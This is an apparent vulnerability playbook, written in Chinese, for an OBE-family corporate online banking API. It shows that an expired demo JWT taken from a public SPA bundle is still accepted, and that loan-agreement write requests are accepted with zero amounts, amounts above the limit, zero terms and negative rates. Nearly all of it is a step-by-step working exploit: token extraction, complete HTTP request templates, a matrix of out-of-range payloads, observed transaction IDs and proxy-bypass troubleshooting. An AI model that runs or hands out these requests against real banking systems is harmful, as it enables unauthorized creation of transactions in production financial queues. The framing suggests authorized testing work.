# OBE 企业网银 acuerdo 写接口：过期演示 JWT + 金额/期限/利率区间零校验

## 结论（一句话）
`POST /obe/modulos/bff-obe-acuerdo-cuenta-corriente/api/v2.0/AltaAcuerdoMultipleFirmante` 所在模块的 BFF 只验 HS256 签名、**不校验 JWT exp**；同时业务侧**完全不校验金额/期限/利率区间**（区间由同模块 `GetTopeMaximoAcuerdo` 自己声明为 5000–10,000,000）。结果是：一枚公开 SPA bundle 里的过期演示令牌即可反复提交写请求，每次 HTTP 200 并返回递增的 `id_transaccion_api_aprobaciones_op`（审批交易号），批量生成待审批交易；账户余额与会计分录不变（`id_asiento`/`id_transaccion` 为 null）。

关联条目：`obe-module-bff-jwt-exp-not-validated-demo-token`（同模块的**只读** exp 缺失利用）。本条是写面 + 业务规则缺失，两者不要混为一条。

## 能力边界（先看清再动手）
| 能做 | 不能做 |
|---|---|
| 以演示身份批量创建进入审批队列的交易记录（写原语） | 改变审批状态：`/obe/modulos/bandeja-aprobaciones/api/v1.0/*` 模块级 401 |
| 越界金额/期限/利率被接受并编号 | 越权到其它企业账户：写目标限定为令牌身份名下的 `id_cuenta_vista` |
| 证明服务端无业务区间校验 | 让交易真实入账：`id_asiento`/`id_transaccion` 始终为 null |

## 前置条件
- 目标为 OBE 系企业网银：SPA 在 `/obe/`，模块 API 在 `/obe/modulos/<modulo>/api/{v1.0,v2.0}/`。
- 零账号。只需一枚从**公开** SPA bundle 中提取的演示 HS256 JWT；exp 过期不影响（本类 BFF 不校验 exp）。
- 直连：`curl --noproxy '*'` 或 Python `requests.Session(); s.trust_env = False`。挂代理会拿到代理页造成假 200。
- 限速 ≥3s/请求；先 GET 摸清账户与区间，再写；写量控制在个位数，避免在生产审批队列里刷数据。

## 第 1 步：取令牌 + 写目标账户
从 `/obe/` 的 JS chunk 里抓演示令牌（grep `eyJhbGciOiJIUzI1NiJ9`），解 payload 看 `usuario`/`exp`。
```http
GET /obe/modulos/bff-obe-acuerdo-cuenta-corriente/api/v1.0/GetListadoCuentasVista HTTP/1.1
Host: <HOST>
Authorization: Bearer <DEMO_JWT>
Accept: application/json
```
判据：`200 OK` + 账户数组。记下 `id_cuenta_vista`（24 位，内含分支-账户-核心系统映射）与 `identificador_unificado`（如 `017-XXXXX-1`）。这就是本令牌可写的账户。

## 第 2 步：取业务区间（作为越界判据）
```http
GET /obe/modulos/bff-obe-acuerdo-cuenta-corriente/api/v1.0/GetTopeMaximoAcuerdo/1 HTTP/1.1
Host: <HOST>
Authorization: Bearer <DEMO_JWT>
```
实测回显：`{"maximo":10000000.0,"minimo":5000.0}`
→ 服务端自己声明了金额区间，后续所有越界判定都以它为准。

## 第 3 步：基线（证明仍是鉴权先行）
```http
GET /obe/modulos/bff-obe-acuerdo-cuenta-corriente/api/v1.0/GetListadoCuentasVista HTTP/1.1
Host: <HOST>
```
期望 `400`/0B（无 Authorization）。若这里就是 200，则不是令牌授权问题，结论要改写。

## 第 4 步：写请求模板（正常参数先打通）
```http
POST /obe/modulos/bff-obe-acuerdo-cuenta-corriente/api/v2.0/AltaAcuerdoMultipleFirmante HTTP/1.1
Host: <HOST>
Authorization: Bearer <DEMO_JWT>
Content-Type: application/json

{
  "id_cuenta_vista": "<24 位账户 id>",
  "es_certificado_mi_pyme": false,
  "salto_mobe": false,
  "acuerdo_seleccionado": {
    "cuenta_numero": "<identificador_unificado>",
    "cuenta_id": "<24 位账户 id>",
    "cuenta_tipo": "CC",
    "cuenta_simbolo": "$",
    "monto": 5000,
    "monto_con_intereses": 5000,
    "fecha_vencimiento_texto": "10/12/2026",
    "fecha_vencimiento": "2026-12-10T00:00:00.000Z",
    "plazo": 30,
    "tasa": 60,
    "tea": 79.59,
    "cftea": 79.59,
    "tasa_con_certificado_mi_pyme": 60
  }
}
```
成功判据（本类接口的统一形态）：
```json
{"id_asiento":null,"id_comprobante":null,"id_transaccion":null,"id_operacion":null,
 "id_transaccion_api_aprobaciones_op":"<递增数字>","estado_transaccion":""}
```
`id_transaccion_api_aprobaciones_op` 即为审批队列里的交易号；`estado_transaccion` 空串、`id_asiento`/`id_transaccion` 为 null 表示"已建单未入账"。

## 第 5 步：越界矩阵（核心 PoC）
同一 body 只改数值，逐项重放，每项之间间隔 ≥3s：

| 变异 | 语义 | 实测结果 |
|---|---|---|
| `monto: 0` | 低于 `minimo=5000` | `200`，新交易号（实测 18562383） |
| `monto: 50000000` | 5× `maximo=10000000` | `200`，新交易号（实测 18562381） |
| `plazo: 0` | 零期限 | `200`，新交易号（实测 18562385） |
| `tasa/tea/cftea: -99` | 负利率 | 同上，同一请求里一并接受 |

四项全部 200 且编号递增、报文同形，才判定"业务区间零校验"。写路径只做类型/空引用检查（缺 `id_cuenta_vista` 或 `acuerdo_seleccionado` 才报错）。

## 第 6 步：边界对照（防止误判为"有校验"）
| 变异 | 结果 | 说明 |
|---|---|---|
| `monto: -5000` | `500 {"codigo":"999","nombre":"ERROR_GENERICO"}` | 后端对负数有非规范化拒绝 |
| `monto: 1e12` | `500 ERROR_GENERICO` | 对超大有溢出类拒绝 |

→ 注意：只有 0 与 20 倍上限被接受才是本条的判据，不要把 500 当成"已修复"。

## 第 7 步：只读复核（确认没落账）
```http
GET /obe/modulos/bff-obe-acuerdo-cuenta-corriente/api/v1.0/GetListadoAcuerdosxPersona HTTP/1.1
Authorization: Bearer <DEMO_JWT>
```
```http
GET /obe/modulos/bff-obe-acuerdo-cuenta-corriente/api/v1.0/GetSumaMontoTotalAcuerdos HTTP/1.1
Authorization: Bearer <DEMO_JWT>
```
实测：`200 "[]"` 与 `200 "0.0"`，即协议列表与协议总额未变化，证明生成的只是审批队列记录。
`GET .../api/v1.0/GetComprobante/<交易号>` 实测返回 `200 application/octet-stream`，但正文是错误 PDF（`Error al obtener el comprobante No: <id>`）；不存在的 id 也同样 200 同类 PDF，**无存在性判别价值**。

## 第 8 步：能力边界验证（必做）
```http
POST /obe/modulos/bandeja-aprobaciones/api/v1.0/rechazo-transaccion HTTP/1.1
Host: <HOST>
Authorization: Bearer <DEMO_JWT>
Content-Type: application/json

{"id":<刚生成的交易号>}
```
实测 `401`（0 字节）；`firma-transaccion` 同样 401；换另一枚过期演示令牌仍 401；无 Authorization 为 400/0B。
→ 结论：写原语只能"制造待审批交易"，**不能**推进审批状态。汇报时不要写成"可执行交易/可放款"。

## 判据汇总（全部满足才成立）
1. 过期演示 JWT 能打 `GetListadoCuentasVista` 拿到账户 id（exp 不校验）。
2. `GetTopeMaximoAcuerdo` 返回明确金额区间，作为对照基准。
3. 正常参数 POST 返回 200 + 递增审批交易号。
4. `monto=0` / 超上限 / `plazo=0` / 负利率 全部 200 且各自分配新号。
5. 只读接口显示协议列表/总额未变、`id_asiento` 为 null（确认非落账）。
6. 审批模块 401（限定危害等级）。

## 失败/误判排查
1. 所有请求都 200 且 body 是 HTML → 走了代理，加 `--noproxy '*'` / `trust_env=False`。
2. 写请求 401 且 `WWW-Authenticate` 提到 issuer/signature → 令牌不属于本 host，回本 host `/obe/` bundle 现取。
3. 401 且 body 0 字节 → 可能已补 exp 校验或模块下线，按证伪处理（可先用第 1 步只读接口确认）。
4. 400/0B → 缺 Authorization，或 body 缺 `id_cuenta_vista`/`acuerdo_seleccionado`。
5. 合法参数 200、越界参数 4xx → 业务校验已修，本条作废。
6. 返回 200 但 `id_transaccion_api_aprobaciones_op` 为 null 或不递增 → 写侧已被改为异步/拒绝，需重新判读。

## 证伪条件
- 用同一过期令牌 + 同一账户 id + 同一 body 复测返回非 200，或返回的交易号不递增；
- `monto=0` 或 `plazo=0` 被 4xx 明确拒绝；
- `GetSumaMontoTotalAcuerdos`/账户余额出现变化（说明真实落账，按红线升级，本条需改写）。